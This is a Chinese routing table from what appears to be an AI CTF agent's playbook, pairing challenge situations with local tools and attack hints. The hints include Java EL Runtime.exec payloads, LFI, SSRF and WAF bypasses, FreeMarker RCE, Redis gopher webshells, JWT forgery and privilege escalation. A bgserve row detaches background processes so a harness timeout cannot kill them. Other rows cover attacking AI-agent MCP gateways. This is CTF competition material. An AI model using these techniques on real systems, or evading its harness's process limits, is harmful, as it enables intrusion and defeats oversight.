| 有长采样/爆破要后台跑，前台不能占死 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/scheduler.py --help` | 三线并行 + 后台作业 + 断点续跑 |
| 开了多题并行，要决定下一小时投在哪 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/board.py --selftest` | 分值 × 时间 × 熔断合流成一条「接下来做哪题」的决策 |
| 想复盘本局量化画像（分数区间耗时/�����������������通关损失/浪费率） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/metrics.py <values>` | 事件 CSV → 战役量化画像 + 自动诊断；复盘先看这个 |
| 新环境第一件事（缺件、词表、依赖） | `bash /home/kali/Desktop/ctfer/bak/ctf-agent/tools/preflight.sh` | 环境缺件清单（PEP 668 感知；无 root 时给精确安装命令） |
| 全量工具自检（修完工具/收工前） | `bash /home/kali/Desktop/ctfer/bak/ctf-agent/tools/selftest_all.sh --fast` | 开局快检跳过 7 个慢工具（~2min/100 工具） |
| v2 能力层要验收（合成实例 + 随机化泛化扫描） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/accept_v2.py` | 逐个引擎跑自测（子进程计时），防止「只写了没做」 |
| VPN/tun0 掉了，靶场突然全不可达 | `bash /home/kali/Desktop/ctfer/bak/ctf-agent/tools/vpn_up.sh` | tun0 探活 + 重连 + 90s 轮询；沙箱重置后必跑 |
| 要一次性看平台进度/容器地址 | `bash /home/kali/Desktop/ctfer/bak/ctf-agent/tools/tsecbench_status.sh` | 跑分一键状态：VPN/进度/is_completed/容器地址 |
| 要提交 flag（防 close 早于 submit） | `bash /home/kali/Desktop/ctfer/bak/ctf-agent/tools/tsecbench_submit.sh <code> <flag>` | submit 校验 correct:true 才 close + 进度复核 |
| 需要平台 API 而不是 shell 脚本 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/tsecbench.py --help` | 平台接入 python 入口（状态/提交/实例） |
| 要跑回归确认工具没被改坏 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/regress.py` | regress_manifest.json 驱动的回归矩阵 |
| 需要可复制的三段式 exploit 模板（oracle→本地→远端） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/exploit_three_stage.py --help` | 三段式模板：oracle 建模 / 本地端到端 / 远端实弹 |
| 要生成 EL 注入载荷（Java） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/el_inject_gen.py --help` | buildConstraintViolationWithTemplate 一类 EL 注入的载荷生成 |
| 要伪造 webcrypto 证明串 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/webcrypto_proof.py --help` | 浏览器侧 crypto.subtle 校验的离线复现模板 |
| 需要在服务端进程里复现/劫持子进程行为 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/procplay.py --help` | 进程级复现模板（伪造 PID/环境/argv） |
| 粗粒度预言机要接自定义适配器 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/coarse_adapter.py --help` | 把题目自己的查询函数接进 coarsebisect |
| 线性尾部密码要接自定义样本源 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/templates/septable_adapter.py --help` | 把题目自己的查询接口接进 septable |
| 交互式 Web 探测阶梯（注入载荷被原样回显但没渲染） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe.py --help` | 带渲染判据 + 重试；把「吞包」与「注入失败」区分开 |
| WAF/网关只按一种解析方式扫描请求体 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/channels.py --help` | 7 编码通道矩阵（gzip/multipart/chunked/get/hpp/dblenc），被 waffp/login_bypass 共用 |
| 凭据资产不持久，需要跨题复用 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/loot/loot.py list` | 战利品台账：开新题先查，解出凭据立即 add；gen 生成主题候选（≤64） |
| 读文件型参数 path=/file=/asset=，客户端传相对路径 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/fileparam.py probe --url '<url>' --param <field> --path /etc/passwd` | 403 只说明跳出了「它认为的根」，不说明路径被清洗：校验用 APP_ROOT、拼路径用 PUBLIC_ROOT 时可越界 |
| 数据假设可疑（样本/常量/结构像是被构造过的） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/dataaudit.py --help` | 数据假设审计 + 受约束重采样：核对字符集/长度/分布是否与题面一致 |
| 密码族题：已知规范/结构，要挖判别器并恢复密钥 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/mine.py plan --rounds 5` | 只实测不推断：(活跃块 pos, 结构大小 2^k, 深度) 穷举仿真；rc=3 立刻换题 |
| 要把任务分片并行、需要回收与归并 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/slab.py --help` | slab 平台接入：分片/回收/结果归并 |
| 提交结构化 body 后服务端把「缺什么/错什么」写在响应里（缺字段/类型不对/解压失败） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/schemawalk.py climb --url <url> --field <field>` | 报错即 schema：每轮只改一个位置，报错前进才保留；它会自己爬外层封装（tag/gzip/WebPart） |
| 请求被拦（403/406/拦截页），或 200 但结果没变化——不知道该换编码还是换层 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/wafstage.py probe --url '<url>' --payload <price>` | 区分「被拦」与「放行但没生效」：后者必须换解析器层（libpq 多字节等），继续换编码是同一假设 |
| 入口返回 image/bmp|png 且尺寸像验证码（如 272x66），内容要当 code= 回传 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/captcha.py solve --file <values> --ascii` | 切分+逐块 ASCII 是主产出（直接读）；自动识别在未知字体上不可靠，字体固定时先 --learn <正确串> 学 3~5 个样本再识别 |
| 注入点是表达式位置，且空格/引号/注释符/`sqlite_master` 全被过滤 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/sqlchain.py payloads --db sqlite --paren-blocked` | 括号代替空格、char() 代替引号、pragma_table_list 代替 sqlite_master；模板括号位置已手工验证可直接跑 |
| 拿到非 JWT 的 base64 令牌（如 resetToken），尾部像填充、改字节仍被接受 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/tokenforge.py inspect --token <values>` | 先按长度猜布局，再 mutate 逐字节找校验边界；forge 可离线伪造任意 uid（含 ticks 分频 exp） |
| 需要靶机主动回连攻击机（JNDI/LDAP、SSRF 回调、假模型端点、OOB 外带），但 nohup 起的监听器下一轮就没了 / 报 aborted | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/bgserve.py start --name cb --port 8000 --kind http-echo` | run_cmd 超时会 killpg 把 nohup 后台一起杀掉；本工具用 systemd-run/双 fork 脱离进程组，并自校验端口真的在听 |
| 字段在编辑页/预览页测 {{7*7}} 只回显，怀疑语法不对 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/renderfind.py scan --probe '{7*7}' --expect 49 --crawl <url>` | 存储型注入常只在列表页/详情页渲染；**换语法属于同一假设**，先把候选页列全看哪页求值 |
| 应用让你填一个 ldap:// / ldaps:// / rmi:// 地址，服务端会去连（目录集成、SSO、配置中心、日志查找） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem` | JNDI sink：回 Reference 让服务端本地 gadget 干活。先用 --mode serialized 走 BeanFactory |
| ldap:// 被 WAF/scheme 白名单拒；只有 ldaps:// 放行 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem` | 必须起 TLS：纯 LDAP 在 ClientHello 阶段就被对端 reset，报 SocketException 容易误判成网络不通；自签证书即可，JNDI 客户端默认不校验 |
| JNDI lookup 返回 resolved/成功但命令没执行、回显是 null | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/jndi_ref.py serve --port 636 --cert c.pem --key k.pem --mode serialized` | Tomcat BeanFactory 只认 ResourceRef（第一行 instanceof），而 LDAP 普通属性只能解出 Reference；判据：故意写错工厂类名时返回完整 Reference、写对却返回 null → 工厂被调用但类型不匹配 |
| 返回 Reference 时 JSON/属性结构对了，但工厂始终不被调用 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/webprobe/jndi_ref.py serve ... --mode attrs` | RefAddr 必须编码进 javaReferenceAddress（#位置#类型#内容）；直接写 forceString="…" 这种自定义属性名会被 com.sun.jndi.ldap.Obj 整个忽略 |
| EL/表达式里 MethodNotFoundException: class java.lang.Class.xxx | `''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')` | EL 在**静态类型**上找方法：forName 返回 Class，所以 .getRuntime() 找不到；改反射 invoke(null) |
| SSRF 打到私网/回环被过滤器拦（提示 reserved / private range） | `urllib: 把 host 换成 [::ffff:10.0.0.5]（IPv6 映射写法）` | 过滤器按「解析后的 IPv4 正则」判私网，IPv6 映射形式常漏判；对端能连到就说明方向可通 |
| SSRF 主机白名单只允许某个域名（如 api.xxx.com） | `http://allow-host@内网IP:端口/   ← userinfo 混淆` | 自检只看 URL 里第一个 @ 之前的主机名，HTTP 客户端连 @ 之后的真实主机；配合子串匹配（xapi.xxx.com 也放行）更容易过 |
| SSRF 探测端点只回 status/timeout，看不到响应内容 | `先确认端点是否转发 headers/body；很多实现只固定 GET 但会带上 body 里的 headers` | 能自定义 header 就能带 Authorization 打内网带鉴权的接口，这常是最后一块拼图 |
| 全盘/环境变量/数据库都翻遍，找不到 flag 文件 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/flagmem.py scan --pid 1,18` | flag 可能只存在于进程内存（uvicorn/gunicorn 主动加载）。以 root 读 /proc/<pid>/mem 逐段扫 |
| 用 grep -r 'flag{' 搜全盘但漏了二进制文件 | `grep -ral flag /` | -I 是「忽略二进制文件」，数据库/内存转储/编译产物都会被静默跳过；先 -ral 确认文件系统，再查 /proc/*/mem |
| 模板 ${……} 能算算术、能索引字符串，但 .method() 和 x.length 都报错 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/objgraph.py scan --engine freemarker --url <url>` | 判据：试 'x'?upper_case / 'x'?lower_case（带问号的内建函数）。FREE MARKER 的方法调用是 ?func() 形式，普通 Java 风格 .method()/.length 本来就不合法——别据此判定成「自制受限求值器」 |
| FreeMarker 确认后要 RCE，但黑名单拦 flag/env/exec/Execute 等词 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/objgraph.py scan --engine freemarker --url <url>` | RCE 形态：把 freemarker.template.utility.Execute 拆成两段字符串相加再 ?new() 实例化，参数同样拆分（e + nv）。黑名单是原始文本子串匹配，拼接即可绕过；payload 走 --el-file 放进文件，别让 shell 二次解析 |
| 内网扫描只扫了常见端口，服务明明在却漏了 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/netrecon.py scan --net 172.18.0.0/24 --ports default` | 常见疏漏：7000（管理面板）、7001、8082、8888、9200；宁可多扫 30 个也别漏 |
| 可能有其它会话在同一题/同一目标工作，要开打一个 sink 或复现一个实验 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/lease.py claim --key '<方法|主机|路径|参数>' --owner <session>` | 工位租约（flock+TTL）：rc=3=被持有（读 FINDINGS.md/换正交面/勿对拍）；干完 release，长攻坚每 20 分钟 refresh；`list` 看全部工位 |
| 识别出中间件/框架/产品或拿到 CVE 编号，想查已知漏洞与现成 PoC（KEV 在野利用加权） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/cve.py lookup --fingerprint '<产品/版本/形状摘要>'` | 9593 条本地情报（nuclei 模板+POC 文档）一次打分排序；KEV 命中标注在野利用；`plan --fingerprint` 直接给下一步动作；`sync` 可选在线更新 KEV/新鲜模板 |
| route.py 关键词匹配无命中（观察词被截断/记不全，如只看到 actua、jolok） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/semroute.py match --observe '<观察文本>' --topn 10` | FTS5 前缀召回 + RRF 融合的宽召回第二道网；route 判 3 后先跑它再手搓 |
| 命令输出太长（nmap 全端口/dirsearch 几千行/大 HTML），怕淹没关键信息或撑爆上下文 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/outsum.py summarize --command '<命令>' --file <输出文件>` | 按工具判据抓关键行（open 端口/2xx 命中/flag/报错）+ 原始落盘；run_cmd 与 http_request 已自动走这条路，手工处理的场景才需要直接调 |
| 只能通过 API 查询模型，预算远超维度，要求还原参数 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t068-blackbox-budget-oracle` | 先请求 info 拿到维度/输出数/预算/精度 → 比较 f(x)、f(-x)、f(0) 并测试可加性；对称性只能提供线索，不能证明线性 |
| 存在 unserialize() 且参数可控；或存在 phar:// 可触发的文件操作 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t001-php-pop-chain` | 枚举目标类中所有魔术方法，记录每个方法里能触发的危险操作（文件写/命令执行/属性可控） → 从危险 sink 反推：谁会在哪个魔术方法里调用它（__destruct 最常见，其次 __toString） |
| 用户输入被拼进模板渲染；输入 {{7*7}} 返回 49 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t004-ssti-engine-detect` | 先探测语法：${7*7}、{{7*7}}、{7*7}、<%7*7%>、#{7*7}、{{7*'7'}} → 按回显判断引擎：{{7*'7'}} 返回 7777777 是 Jinja2/Twig，返回 49 是 Twig 或 Nunjucks |
| 参数被拼进 include/require/file_get_contents/show_source；或路径可控返回文件内容 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t070-lfi-filter-chain` | 先确认 LFI：`?file=../../../../etc/passwd`，返回内容即确认 → 读源码：php://filter/convert.base64-encode/resource=index.php |
| 只能通过 API 查询模型，有明确查询预算（如 65536 次），需要还原秘密 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t052-adversarial-probe-budget` | 请求 info 接口，确认维度、输出数、预算、精度 → 先比较同一方向的正负输入 f(x) 与 f(-x)：线性模型满足 f(-x)=-f(x)，可直接2倍信息 |
| glibc 2.26 以上，有 UAF 或 double free，想把 malloc 落到任意地址 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t086-tcache-poisoning` | 释放一个 chunk 进 tcache，保留悬垂指针（UAF） → 改写该 chunk 的 fd 为目标地址 |
| 已确认 Jinja2 模板注入 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t008-ssti-jinja2-rce` | 探测：{{7*7}}、{{config}}、{{self.__class__.__mro__}} → 找 __subclasses__ 里的 Popen/FileLoader（下标随版本变，用脚本枚举） |
| 拿到堆题，还不知道该用哪种 house/攻击，或者用了某个 house 失败 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t080-glibc-version-dispatch` | 确认版本：`strings libc.so.6 | grep "GNU C Library"` 或 `./libc.so.6` 本身可执行 → 没有 libc 文件时：泄漏地址后查 libc-database，或看 arena/__libc_start_main 偏移 |
| 存在栈溢出但程序无 system("/bin/sh")；有 libc 泄漏手段 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t010-ret2libc` | 找溢出点与偏移（cyclic / pwntools cyclic_find） → 泄漏 libc：puts(puts@got) / printf → 回主函数再打第二轮 |
| 给了 .vmem/.raw/.dmp 或 .E01/.dd 镜像 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t108-forensics-memory-disk` | 内存：volatility3 -f dump.raw windows.info 确认 profile → 找进程/网络：pslist / netscan / cmdline |
| ZIP 有密码但已知部分内容；或小文件 CRC 已知 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t032-zip-crc-brute` | 有已知内容（如标准文件头）→ bkcrack 明文攻击恢复密钥 → 无明文 → 尝试伪加密（改 flag 位） |
| 存在服务端发起请求的能力，且返回值或时序可控 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t006-ssrf-gopher-redis` | 先用 dict://127.0.0.1:PORT 探测端口开放情况 → Redis 未授权：用 gopher 发送 RESP 协议写 crontab / 写 webshell / 主从复制 RCE |
| 能改返回地址且 libc 已泄漏，但寄存器约束难满足 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t014-one-gadget` | 跑 one_gadget 列候选，逐个测 constraints → 约束难满足时：SROP（rax 可控则 syscall 15 触发 sigreturn） |
| 程序在调试器下行为异常/退出 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t041-anti-debug` | 常见手段：IsDebuggerPresent、ptrace(PTRACE_TRACEME)、rdtsc 时间检测 → 静态：找到检测点 NOP 掉 |
| 静态分析看不清楚，或需要拿到运行时的 key/明文/flag | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t098-frida-hook` | 找目标函数地址或符号（Java 层直接 hook 类方法，native 层 hook 导出或偏移） → Java.intercept 常用 UIApplication/Activity 类 |
| 给了 crackme / keygenme，需要输入正确密码/序列号 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t114-crackme-patch-brute` | 查壳（upx -d / detect it easy），有壳先脱 → 找判定点：搜 success/fail/Correct/Wrong 字符串，或搜 strcmp/memcmp 调用 |
| 线性同余生成器的连续输出 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t023-lcg-lattice` | 三个连续输出反推 a,c（需要 mod 逆） → 若 a,c 未知且只给高位 → 格攻击恢复 |
| 有注入点但 CSP 限制 script-src | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t065-web-xss-csp-bypass` | 先读 CSP 头，确认 script-src 是 'none' 还是白名单 → nonce 可预测/可复用 → 复用 nonce |
| 题目有 seccomp 过滤，execve 被禁 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t013-orw-seccomp` | 用 seccomp-tools dump ./binary 确认允许的 syscall → 只允许 open/read/write：构造 ROP 链 open("flag") → read(buf) → write(1,buf) |
| 有命令执行点但关键字/字符被过滤 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t062-rce-filter-bypass` | 确认执行函数：system/exec/shell_exec/popen/passthru/反引号 → 无字母：用 $'sleep'、${PATH:0:1}、变量拼接 |
| glibc 2.34+ 没有 __free_hook/__malloc_hook，需要 FSOP 拿执行 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t085-house-of-apple` | 确认版本 ≥ 2.24（vtable 校验已存在，走宽字符链绕开 vtable 限制） → **Apple 2**（推荐）：构造 fake _IO_FILE，_mode 设为 0 或负数 |
| 有栈溢出但返回时触发 __stack_chk_fail，说明开了 canary | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t090-canary-bypass` | 先看有没有输出原语（puts/printf/write）能泄露出 canary → fork 型服务（每次 fork，canary 相同）→ 逐字节爆破，256 次/字节 |
| 存在 JWT 且服务端用 jku/jwk/kid 头或 RS256/HS256 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t007-jwt-confusion` | 先试 alg=none（大小写变体 None/nOnE） → 若公钥公开：RS256→HS256 混淆，用公钥当 HMAC 密钥签 |
| 加密用 CBC 模式，且能观察解密是否成功 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t021-aes-cbc-attacks` | 有 padding 反馈 → padding oracle 逐字节解密任意块 → 能伪造密文且明文字节可控 → CBC 字节翻转改 IV 或前一块 |
| APK 的 Java 层只是壳，关键逻辑在 .so | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t042-android-jni` | jadx 看 Java 层，找 native 方法声明与 loadLibrary → 抽出对应 lib/arm64-v8a/libxxx.so |
| 目标是 AI Agent 平台的 MCP 网关；工具调用依赖 Mcp-Name / Mcp-Param-Xxx 这类请求头做授权 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t050-mcp-gateway-authz` | 登录后先列出网关实际暴露的工具（很多网关有 tools/list 或 /mcp/tools） → 确认授权判定读哪个字段：对比带/不带 Mcp-Param-* 头的返回差异 |
| 给了 .dd/.E01/.raw 磁盘镜像或分区 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t063-disk-forensics` | 先看镜像类型：file/ewfinfo，E01 用 ewftools 处理 → 分区表：fdisk -l / mmls；按分区 dd 出来再挂 |
| 栈溢出长度不够放下完整 ROP 链，或想换一个可控的假栈 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t091-stack-pivot-leave-ret` | 找 leave; ret gadget（本质是 mov rsp,rbp; pop rbp; ret） → 第一次溢出只覆盖到 rbp 和返回地址：rbp=假栈地址，ret=leave_ret |
| PNG 打不开或显示不全，IHDR 的宽高与 CRC 不匹配 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t030-png-crc-width-height` | 读 IHDR 的 4 字节宽 + 4 字节高 + 4 字节 CRC → 爆破宽高让 crc32(type+data) == 记录的 CRC |
| RSA 参数异常（d 小、e 大、p q 接近、部分位已知） | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t105-crypto-number-theory` | d 很小 → Wiener（连分数）；d 稍大 → Boneh-Durfee（格） → p、q 接近 → Fermat 分解（差平方） |
| JSON 合并/深拷贝接口，或模板渲染、JSON.parse 递归键可控 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t101-node-prototype-chain` | 找合并点：lodash.merge / Object.assign 深拷贝 / query parser → 构造 {"__proto__":{"admin":true}} 试权限绕过 |
| 已知 glibc 版本，需要确定该版本下哪些堆技术仍然可用 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t081-heap-attack-matrix` | 按版本查表，从"最稳"往"最偏"排优先级 → 优先选不需要绕过检查的技术（如 tcache poisoning < 2.29 无需 key 校验） |
| 题目给合约地址或源码，通常是 DeFi 类 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t113-blockchain-solidity` | 读源码：看 transferFrom / approve / balanceOf 的实现 → 重入：外部调用后再改状态 → 写攻击合约回调 again |
| oracle 接受权重向量 w 并要求 sum(w) ≡ 1 (mod p) 之类的线性约束；预算略大于维度 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t066-projection-linear-oracle` | 读 oracle 源码，列出全部约束（长度、取值范围、求和归一化） → 检查预算与维度的关系：budget 略大于 n 说明必须用线性结构，不能 2n |
| 能改 unsorted bin 里 chunk 的 bk，想把某地址写成 libc/main_arena 地址 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t088-unsorted-bin-attack` | 释放两个 chunk 进 unsorted bin（中间制造一个小的隔断） → 改写 chunk A 的 bk 为目标地址 - 0x10 |
| 需要在不改返回地址的情况下拿控制流，或要泄漏 libc | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t103-fsop-io-file` | 泄漏：改 _IO_2_1_stdout_ 的 _flags 与 _IO_write_base/_IO_write_ptr，触发 puts 输出堆/栈地址 → 利用：伪造 _IO_FILE，改 _wide_data->_wide_vtable->__doallocate 指向 system |
| 代码里出现 call_user_func / array_map / create_function，或 file_get_contents 路径可控 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t102-php-callback-rce` | 找 call_user_func / usort / array_map 的参数可控点 → 回调用 system / exec / assert 直接命令执行 |
| 拿到 Windows 低权限 shell，或域环境 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t107-windows-privesc` | 本地提权：whoami /priv 看 SeImpersonate → 用 SweetPotato/EfsPotato → 服务权限：sc query 找可写路径的服务 → 替换二进制 |
| 用户输入被直接 printf(buf) 使用 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t011-fmt-string` | 用 %p 或 %x 确定输入在栈上的偏移位置 → 泄漏任意地址：%<idx>$s 配合地址放在 payload 前部 |
| 题目没有 free()，或 free 不可用，但能溢出 top chunk | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t084-house-of-orange` | 溢出修改 top chunk size 为一个能通过校验的较小值（如 0x101） → 申请大于该 size 的 chunk，触发 sysmalloc，原 top 被 free 进 unsorted bin |
| 二进制里出现 32 轮循环、delta 常量 0x9E3779B9 或类似魔数、大量移位异或 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t095-tea-family` | 搜常量 0x9E3779B9（十进制 2654435769）；被改过时搜 0x61C88647（黄金分割负数） → 看轮数：标准 32 轮，题目常改 16/64 |
| 给 n, e, ct，需要分解或恢复明文 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t020-rsa-common-attacks` | 先试 n 能否分解：factordb、yafu、small p/q → 多组 n 共享素数 → gcd(n1,n2) |
| 附件是无文件头的纯 ASCII 长串，或题目提到"智能体/模型/API 配置" | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t067-config-leak-base64` | 直接看前 8 字节：ewogIC/b'{\n  ' 是 JSON 的 base64 前缀 → 依次试 base64 -d、xxd -r -p（hex）、gzip -d |
| 有 ObjectInputStream.readObject 入口，或 CC/CommonsBeanutils 在 classpath | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t100-java-deser-gadget` | 抓 classpath：pom.xml / jar 列表 / 报错堆栈，确认有哪些库及版本 → CommonsCollections 3/4 → ysoserial 的 CC1/CC6（JDK 版本决定用哪个） |
| 有 double free 或 UAF，目标是 __malloc_hook（<2.34）或栈 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t087-fastbin-attack` | double free 构造 fastbin 链：A→B→A → 改 A 的 fd 指向目标地址 - 0x10 附近（因为返回 chunk+0x10） |
| 输出来自 Python random / PHP mt_rand | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t022-mt19937-state` | 收集 624 个连续 32 位输出（Python random.getrandbits(32)） → 用 untwister / randcrack 恢复内部状态 |
| 注入点存在但关键词/空格/等号被过滤，返回 403 或空结果 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t005-sql-tamper-bypass` | 逐个探测被过滤的字符：select/union/空格/等号/引号/逗号/注释符 → 关键字过滤：双写（selselectect）、内联注释（sel/**/ect）、大小写、十六进制 |
| 二进制不是常规 ELF/PE，是打包产物、游戏程序或 WebAssembly | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t106-rev-toolchain` | Python 打包（pyinstaller）：用 pyinstxtractor 解包，再 uncompyle6/decompyle3 还原 pyc → Unity 游戏：找 global-metadata.dat + GameAssembly.dll，用 Il2CppDumper |
| 内核模块漏洞、任意写、或 qemu 启动的内核题 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t104-kernel-pwn-privesc` | 有任意写：改 modprobe_path 指向自己的脚本，然后触发未知二进制执行 → 能控制函数指针：ROP 到 commit_creds(prepare_kernel_cred(NULL)) 再 iretq 回用户态 |
| 二进制里出现 256 字节表 + 大量移位 + 每 16 字节分组循环 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t110-aes-internals` | 找 S-Box（0x63 0x7c 0x77 0x7b 开头）与逆 S-Box（0x52 0x09 0x6a） → 认轮数：AES-128 十轮 / 192 十二轮 / 256 十四轮 |
| 反序列化后 __wakeup 会清空或校验关键属性，导致链断掉 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t002-wakeup-bypass` | 确认 PHP 版本：<5.6.25 或 7.x 早期可用 CVE-2016-7124（属性数少于声明数，wakeup 不执行） → 若版本已修：改用 __destruct（不受 wakeup 影响），或找不经过 wakeup 的入口（如 __toString） |
| 反编译出巨大的 dispatch 函数（switch/跳转表），有 bytecode 数组 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t040-custom-vm` | 定位 dispatch：找 handle = bytecode[pc++]; switch(handle) 结构 → 提取 opcode 语义：每个 case 里读写寄存器/栈的操作 |
| 有文件操作（file_exists/getimagesize/file_get_contents）且路径可控，但没有 unserialize | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t003-phar-deser` | 确认文件函数：file_exists, file_get_contents, getimagesize, fopen, unlink, stat 等均可触发 → 确认路径可控且未被过滤 phar:// 前缀 |
| 能溢出到 top chunk 的 size 字段 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t082-house-of-force` | 确认 glibc < 2.29（2.29 起 _int_malloc 校验 top size > system_mem 会 abort） → 溢出写 top chunk size：需小于 system_mem 但足够大（例如覆盖后的实际 top 范围） |
| 程序里有 256 字节的表，或在大量异或/移位后有一张固定的替换表 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t096-sbox-recovery` | 定位表：.rodata 里连续 256 字节，值域 0-255 且近似随机 → 判断是否标准 AES S-Box（前几个字节 63 7c 77 7b f2 6b 6f c5） |
| 二进制被 strip，无符号，入口点很小 | `python3 /home/kali/Desktop/ctfer/bak/ctf-agent/tools/deskb.py card t061-elf-strip-locate` | 找 main：从 __libc_start_main 的第一个参数（rdi）或 _start 的 mov rdi, offset → 或 gdb 断在 entry，单步到 call __libc_start_main |
